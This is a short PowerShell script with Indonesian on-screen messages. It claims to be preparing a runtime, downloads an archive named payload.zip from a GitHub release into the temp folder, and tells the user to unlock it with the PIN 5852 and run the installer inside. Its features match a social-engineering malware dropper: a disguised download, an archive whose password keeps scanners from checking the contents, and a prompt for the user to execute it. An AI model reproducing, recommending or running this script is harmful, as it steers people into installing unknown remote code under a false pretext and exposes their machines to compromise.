$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-il.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/quynhvtcontact-netizen/peroxy-il/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
